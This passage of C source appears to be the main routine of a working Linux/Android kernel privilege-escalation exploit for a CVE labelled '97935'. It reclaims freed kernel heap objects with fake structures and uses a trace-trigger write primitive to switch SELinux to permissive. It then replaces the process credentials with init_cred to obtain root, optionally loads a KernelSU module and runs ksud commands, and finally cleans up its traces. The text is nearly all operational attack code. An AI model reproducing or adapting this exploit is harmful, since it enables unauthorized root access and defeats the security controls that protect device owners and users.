	if (kread_bytes(D + ETD_PRIVATE_DATA + 1, (uint8_t *)&q, 7) != 0)
		FAIL("S3 kread D->private_data failed");
	H = q << 8;
	logmsg("[+] S3 H = *(D+0x30) = 0x%llx\n", (unsigned long long)H);
	if ((H >> 48) != 0xffff || (H & 0x7ff)) {
		logmsg("[-] FAIL: H not a plausible kmalloc-2k pointer\n");
		return park_if_live();
	}
	logmsg("[*] S3 H=0x%llx (fields validated after D is safely held)\n",
	       (unsigned long long)H);

	/* ---- S4: reclaim D with blocked sendmsg ctl_buf(124) ---- */
	memset(fake_d, 0, sizeof(fake_d));
	put64(fake_d, 0x00, 124);		/* cmsg_len = 124 */
	put32(fake_d, 0x08, 0x41414141);	/* cmsg_level -> ref */
	put32(fake_d, 0x0c, 0);			/* cmsg_type -> flags */
	put64(fake_d, ETD_PRIVATE_DATA, H);
	put64(fake_d, ETD_NAME, D + 0x70);
	put64(fake_d, ETD_NAMED_LIST, named);		/* next */
	put64(fake_d, ETD_NAMED_LIST + 8, named);	/* prev */
	put64(fake_d, ETD_NAMED_DATA, 0);
	memcpy(fake_d + 0x70, S1_T2_NAME, 9);	/* "name=foo\0" */

	/* fire blocked-ctl workers one by one until one lands on D */
	{
		int d_ok = 0;

		for (int i = 0; i < g_s4_n; i++) {
			uint32_t refv = 0;
			int fr = s4_fire_one(i, fake_d);

			if (fr != 0) {
				logmsg("[-] FAIL: s4_fire_one(%d) rc=%d\n", i,
				       fr);
				return park_if_live();
			}
			if (kread_u32(D + ETD_REF, &refv) != 0) {
				logmsg("[-] FAIL: read D->ref failed\n");
				return park_if_live();
			}
			if (refv == 0x41414141u) {
				d_ok = 1;
				logmsg("[+] S4 D reclaimed by worker %d\n", i);
				break;
			}
			logmsg("[*] S4 worker %d landed elsewhere (D.ref=0x%x)\n",
			       i, refv);
		}
		if (!d_ok) {
			logmsg("[-] FAIL: no S4 worker landed on D\n");
			return park_if_live();
		}
	}
	{
		uint64_t v = 0;

		if (kread_u64(D + ETD_PRIVATE_DATA, &v) != 0 || v != H) {
			logmsg("[-] FAIL: fake D not in place (D+0x30=0x%llx want 0x%llx)\n",
			       (unsigned long long)v, (unsigned long long)H);
			return park_if_live();
		}
		{
			/* name (0x50) + named_list.next/prev (0x58/0x60): three
			 * nonzero pointer qwords -> one kread window */
			uint64_t nv[3] = { 0, 0, 0 };

			if (kread_bytes(D + ETD_NAME, nv, 24) != 0 ||
			    nv[0] != D + 0x70 || nv[1] != named ||
			    nv[2] != named) {
				logmsg("[-] FAIL: fake D name/list mismatch (name=0x%llx next=0x%llx prev=0x%llx)\n",
				       (unsigned long long)nv[0],
				       (unsigned long long)nv[1],
				       (unsigned long long)nv[2]);
				return park_if_live();
			}
		}
	}
	logmsg("[+] S4 fake D in place (private_data=H, name=D+0x70, list=head)\n");

	/* ---- S5: reclaim H with 1600B AF_UNIX dgram skb data ---- */
	build_fake_h(fake_h, H, H + 0x700, slide_init_cred);
	{
		int h_ok = 0;

		for (int i = 0; i < 6; i++) {
			uint64_t mg = 0;

			rc = pin_cpu(g_cpu_a);
			if (rc)
				FAIL("S5 pin CPU_A failed rc=%d", rc);
			if (send(hpair[i][0], fake_h, FAKE_H_LEN, 0) !=
			    FAKE_H_LEN)
				FAIL("S5 send fake H pair %d errno=%d", i,
				     errno);
			/* the magic word sits at H+0x400 inside the payload
			 * (the SLUB freepointer slot): a match proves the
			 * 1600B dgram skb data we just sent owns H */
			if (kread_u64(H + 0x400, &mg) == 0 &&
			    mg == FAKE_H_MAGIC) {
				h_ok = 1;
				hp_idx = i;
				logmsg("[+] S5 H reclaimed by pair %d\n", i);
				break;
			}
			logmsg("[*] S5 pair %d missed H (magic=0x%llx)\n",
			       i, (unsigned long long)mg);
		}
		if (!h_ok) {
			logmsg("[-] FAIL: no S5 pair landed on H\n");
			return park_if_live();
		}
	}
	logmsg("[+] S5 fake H in place\n");

	/* ---- S6: task_struct lookup via init_pid_ns.idr xarray ---- */
	if (kread_u64(slide_init_pid_ns + PIDNS_IDR_XA_HEAD, &q) != 0)
		FAIL("S6 kread xa_head failed");
	logmsg("[*] S6 xa_head=0x%llx\n", (unsigned long long)q);
	{
		uint64_t entry = q;
		uint64_t node = 0;
		uint8_t shift = 0;

		for (int depth = 0; depth < 8; depth++) {
			if (!((entry & 3) == 2 && entry > 4096))
				break;
			node = entry - 2;
			if (kread_u8(node + XA_NODE_SHIFT, &shift) != 0)
				FAIL("S6 kread xa_node shift failed");
			{
				unsigned int off = ((unsigned int)g_tid >>
						    shift) & (XA_CHUNK_SIZE - 1);
				uint64_t slot_addr = node + XA_NODE_SLOTS +
						     (uint64_t)off * 8;

				if (kread_u64(slot_addr, &entry) != 0)
					FAIL("S6 kread xa_node slot failed");
			}
			logmsg("    depth %d node=0x%llx shift=%u -> 0x%llx\n",
			       depth, (unsigned long long)node, shift,
			       (unsigned long long)entry);
		}
		if (!entry || (entry & 7)) {
			logmsg("[-] FAIL: struct pid lookup failed (entry=0x%llx)\n",
			       (unsigned long long)entry);
			return park_if_live();
		}
		if (kread_u64(entry + PID_TASKS, &q) != 0)
			FAIL("S6 kread pid->tasks failed");
		task = q - TASK_PID_LINKS;
		logmsg("[+] S6 pid=0x%llx task=0x%llx\n",
		       (unsigned long long)entry, (unsigned long long)task);
		if ((task >> 48) != 0xffff || (task & 7)) {
			logmsg("[-] FAIL: task pointer implausible\n");
			return park_if_live();
		}
	}
	memset(comm_buf, 0, sizeof(comm_buf));
	if (kread_bytes(task + TASK_COMM, comm_buf, 8) != 0 ||
	    memcmp(comm_buf, "cve97935", 8) != 0) {
		logmsg("[-] FAIL: task comm mismatch (got %.8s)\n", comm_buf);
		return park_if_live();
	}
	logmsg("[+] S6 comm verified: %.8s\n", comm_buf);

	{
		uint64_t cr[2] = { 0, 0 };

		if (kread_bytes(task + TASK_REAL_CRED, cr, 16) != 0)
			FAIL("S6 kread task cred pointers failed");
		real_cred_v = cr[0];
		cred_v = cr[1];
	}
	logmsg("[+] S6 real_cred=0x%llx cred=0x%llx\n",
	       (unsigned long long)real_cred_v, (unsigned long long)cred_v);
	if ((cred_v >> 48) != 0xffff || (real_cred_v >> 48) != 0xffff) {
		logmsg("[-] FAIL: cred pointer implausible\n");
		return park_if_live();
	}

	/* read selinux_state[0..15] in one kread (enforcing byte + rest) */
	{
		uint64_t sv[2] = { 0, 0 };

		if (kread_bytes(slide_selinux, sv, 16) != 0)
			FAIL("S6 kread selinux_state failed");
		sel_q = sv[0];
		sel_q2 = sv[1];
	}
	logmsg("[+] S6 selinux_state[0..7]=0x%016llx (enforcing=%u init=%u)\n",
	       (unsigned long long)sel_q, (unsigned)(sel_q & 0xff),
	       (unsigned)((sel_q >> 16) & 0xff));
	/* 6.6.139 pure mode: no sig_enforce symbol.  selinux_state[8..15] is
	 * only needed by the bundle path, but read it anyway (harmless). */
	logmsg("[+] S6 selinux_state[8..15]=0x%016llx\n",
	       (unsigned long long)sel_q2);

	/* ---- S7 (enforcing=1 variant): never write selinux_state ---------- */
	if (g_enforcing) {
		rc = enf_run(H, D, named, cred_v, hpair, hp_idx, fake_h,
			     slide_global_trace);
		return rc == 0 ? 0 : 1;
	}

	/* ---- S7: W3 (enforcing=0) -> W1+W2 (cred) -> cleanup -> restore ---- */
	{
		uint64_t cred_target = task + TASK_REAL_CRED;
		uint64_t new_q = sel_q & ~0xffULL;
		const char *scr = getenv("CVE97935_S7_SCRATCH");

		if (scr && scr[0] == '1')
			cred_target = H + 0x740;

		/* Pre-T2 (kread still safe): replace H's payload with the W3
		 * 2-var payload via the 1:1 rotation (h_reload_nv) and confirm
		 * the magic word at H+0x400 (the SLUB freepointer slot) instead
		 * of the old 10-kread structural audit. */
		build_fake_h2(fake_h, H, slide_selinux, new_q, sel_q2);
		{
			int w3_ok = 0;

			for (int t = 0; t < 4 && !w3_ok; t++) {
				uint64_t m = 0;

				if (h_reload_nv(hpair, hp_idx, fake_h, 6) != 0)
					break;
				if (kread_u64(H + 0x400, &m) == 0 &&
				    m == FAKE_H_MAGIC) {
					w3_ok = 1;
				} else {
					logmsg("[*] S7 W3 reload try %d magic=0x%llx\n",
					       t, (unsigned long long)m);
				}
			}
			if (!w3_ok)
				FAIL("S7 W3 payload reload failed");
			logmsg("[+] S7 W3 payload in place (magic)\n");
		}

		/* drop the read trigger so only T2 fires on the next kick */
		rc = write_trig(READ_TRIGGER_RM);
		logmsg("[*] S7 removed read trigger rc=%d\n", rc);

		rc = pin_cpu(g_cpu_b);
		if (rc)
			FAIL("pin CPU_B before T2 failed rc=%d", rc);
		{
			char cmd[256];

			snprintf(cmd, sizeof(cmd), T2_TRIGGER_FMT, g_tid);
			logmsg("[*] S7 registering T2: %s", cmd);
			rc = write_trig(cmd);
			logmsg("[*] S7 T2 write returned rc=%d\n", rc);
			if (rc)
				FAIL("T2 registration rc=%d (%s)", rc,
				     strerror(-rc));
		}
		/* After T2 registration: NO kreads, NO hist trigger add/remove,
		 * never read rss_stat/trigger or rss_stat/hist.  H reloads are
		 * blind sends (h_reload_nv), verified via sysfs side effects. */

		/* W3: selinux_state.enforcing = 0 */
		fire_t2();
		rc = read_int_file("/sys/fs/selinux/enforce");
		for (int t = 0; t < 6 && rc != 0; t++) {
			build_fake_h2(fake_h, H, slide_selinux, new_q, sel_q2);
			if (h_reload_nv(hpair, hp_idx, fake_h, 6) != 0)
				break;
			fire_t2();
			rc = read_int_file("/sys/fs/selinux/enforce");
		}
		logmsg("[*] W3 enforcing=0 -> enforce=%d\n", rc);
		if (rc != 0)
			FAIL("W3 selinux flip failed (enforce=%d)", rc);

		/* W1+W2: real_cred = cred = &init_cred -> uid 0 */
		build_fake_h2(fake_h, H, cred_target, slide_init_cred,
			      slide_init_cred);
		for (int t = 0; t < 8; t++) {
			if (h_reload_nv(hpair, hp_idx, fake_h, 6) != 0)
				break;
			fire_t2();
			if (getuid() == 0 && geteuid() == 0)
				break;
		}
		logmsg("[*] W1+W2 uid=%u euid=%u\n",
		       (unsigned)getuid(), (unsigned)geteuid());
		if (getuid() != 0 || geteuid() != 0)
			FAIL("W1+W2 failed uid=%u euid=%u",
			     (unsigned)getuid(), (unsigned)geteuid());
		logmsg("[+] W1+W2 OK: uid=%u euid=%u (real_cred=cred=&init_cred)\n",
		       (unsigned)getuid(), (unsigned)geteuid());

		/* proof file write (post-swap; allowed while permissive) */
		{
			int u0 = (int)getuid(), e0 = (int)geteuid();
			char pb[128];
			int pn = snprintf(pb, sizeof pb,
					  "PROOF uid=%d euid=%d pid=%d\n",
					  u0, e0, (int)getpid());

			if (g_proof_fd >= 0)
				(void)!write(g_proof_fd, pb, (size_t)pn);
			(void)!write(2, pb, (size_t)pn);
		}
		{
			char sb[4096];
			int n = read_small("/proc/self/status", sb, sizeof sb);

			if (n > 0) {
				char *p = strstr(sb, "CapEff:");

				if (p) {
					char *nl = strchr(p, '\n');

					if (nl)
						*nl = 0;
					logmsg("[+] %s\n", p);
				}
			}
		}

		/* Deep cleanup phase 1 (T2 still live, permissive root): close
		 * hist_vars, recover T2, unlink it from the named list.  Must
		 * succeed before we may exit; otherwise keep D/H alive (park). */
		rc = cleanup_phase1(H, hpair, hp_idx, fake_h, slide_named, D,
				    slide_global_trace);
		logmsg("[*] cleanup phase1 rc=%d\n", rc);
		if (rc != 0) {
			logmsg("[!] cleanup phase1 failed: parking (T2/state still live)\n");
			g_t2_live = 1;
			return park_if_live();
		}

		/* Bundle mode: load kernelsu.ko in-process + KSU userspace stage
		 * (99490/53361 loading method), still permissive root and before
		 * the creds are restored.  The bundle work runs on a big core
		 * (g_helper_cpu) rather than the little CPU_B used for traces. */
		if (g_bundle_dir) {
			int bp = bundle_prep_finish();

			if (bp == 0 && g_bundle_ready) {
				int dr;

				if (pin_cpu(g_helper_cpu) != 0)
					logmsg("[!] pin helper CPU %d failed (continuing)\n",
					       g_helper_cpu);
				dr = run_dynload();
				logmsg("[*] DYNLOAD rc=%d\n", dr);
				if (dr == 0) {
					int ck = klog_has("Crowning manager:");

					if (ck == 1) {
						logmsg("[+] ksu-crown: Crowned at load (klogctl)\n");
					} else {
						logmsg("[*] ksu-crown: klog check=%d, fallback set-enabled\n",
						       ck);
						(void)run_shell_logged("crown",
							"PATH=/system/bin:/system/xbin; "
							"/data/adb/ksud manager set-enabled true; echo SET_RC=$?; "
							"sleep 1; dmesg 2>/dev/null | grep 'Crowning manager:' | tail -1; "
							"cat /sys/fs/selinux/enforce");
					}
					ksu_userspace_stage();
				} else {
					logmsg("[-] dynload failed rc=%d (continuing to restore enforce)\n", dr);
				}
			} else {
				logmsg("[-] bundle prep failed; skipping dynload\n");
			}
		}

		logmsg("[+] CVE97935_RESULT result=ROOT uid=%u euid=%u slide=0x%llx\n",
		       (unsigned)getuid(), (unsigned)geteuid(),
		       (unsigned long long)g_slide);

		/* Open /sys/fs/selinux/enforce and the synth event enable file
		 * now, while uid 0 + permissive: after restore_creds we are
		 * shell again and DAC would refuse O_WRONLY on these 0640/0644
		 * files, but an already-open fd keeps its write permission. */
		{
			int enfd = open("/sys/fs/selinux/enforce",
					O_WRONLY | O_CLOEXEC);
			int syfd = open(TRACE_DIR "/events/synthetic/" SYNTH_NAME
					"/enable", O_WRONLY | O_CLOEXEC);
			ssize_t wn;

			if (enfd < 0)
				logmsg("[!] open enforce failed errno=%d\n", errno);
			if (syfd < 0)
				logmsg("[!] open synth enable failed errno=%d\n",
				       errno);

			/* Last T2 write: put the original creds back. */
			rc = restore_creds(H, hpair, hp_idx, fake_h, task,
					   real_cred_v, cred_v, orig_uid,
					   orig_euid);
			if (rc != 0) {
				logmsg("[!] cred restore failed: parking (T2/state still live)\n");
				g_t2_live = 1;
				return park_if_live();
			}

			/* Phase 2 (no T2 writes left; shell uid + permissive):
			 * remove T2 / read trigger / enable+disable triggers,
			 * clear synth enable bit and delete the synth event. */
			rc = cleanup_phase2(syfd);
			logmsg("[*] cleanup phase2 rc=%d\n", rc);
			if (rc != 0) {
				logmsg("[!] cleanup phase2 failed: parking (T2/state still live)\n");
				g_t2_live = 1;
				return park_if_live();
			}
			/* Nothing refers to the fake D (blocked ctl_buf) or fake H
			 * (dgram skb) any more: exiting frees them safely. */
			g_t2_live = 0;

			/* Restore enforcing through the pre-opened fd (write()
			 * calls avc_has_perm, which returns 0 while
			 * !enforcing_enabled()). */
			if (enfd >= 0) {
				int we;

				wn = write(enfd, "1\n", 2);
				we = errno;
				close(enfd);
				logmsg("[*] restore enforce write=%zd errno=%d now=%d\n",
				       wn, wn == 2 ? 0 : we,
				       read_int_file("/sys/fs/selinux/enforce"));
			}
		}

		/* Final state audit (shell uid, no root needed for these reads):
		 * enforce=1, tracing_on=0, rss_stat trigger clean, synth event
		 * gone.  Logged for the run report; failures here do not park
		 * (T2/D/H are already unwound). */
		{
			char tb[2048], sb[1024];
			int tn = read_small(TRIGGER_PATH, tb, sizeof tb);
			int sn = read_small(SYNTH_PATH, sb, sizeof sb);
			int hist_left = (tn > 0 && strstr(tb, "hist:")) ? 1 : 0;
			int synth_left = (sn > 0 && strstr(sb, SYNTH_NAME)) ? 1 : 0;

			logmsg("[+] FINAL STATE enforce=%d tracing_on=%d hist_left=%d synth_left=%d\n",
			       read_int_file("/sys/fs/selinux/enforce"),
			       read_int_file(TRACING_ON), hist_left,
			       synth_left);
			if (hist_left || synth_left ||
			    read_int_file("/sys/fs/selinux/enforce") != 1)
				logmsg("[!] FINAL STATE not clean (enforce=%d hist=%d synth=%d)\n",
				       read_int_file("/sys/fs/selinux/enforce"),
				       hist_left, synth_left);
		}
	}

	/* Clean exit: kernel state was fully unwound (T2 gone, hist_vars
	 * empty, no trigger left) and task->real_cred/cred are the original
	 * creds again, so exit_creds releases them like any normal exit. */
	logmsg("[+] exit clean\n");
	return 0;
}
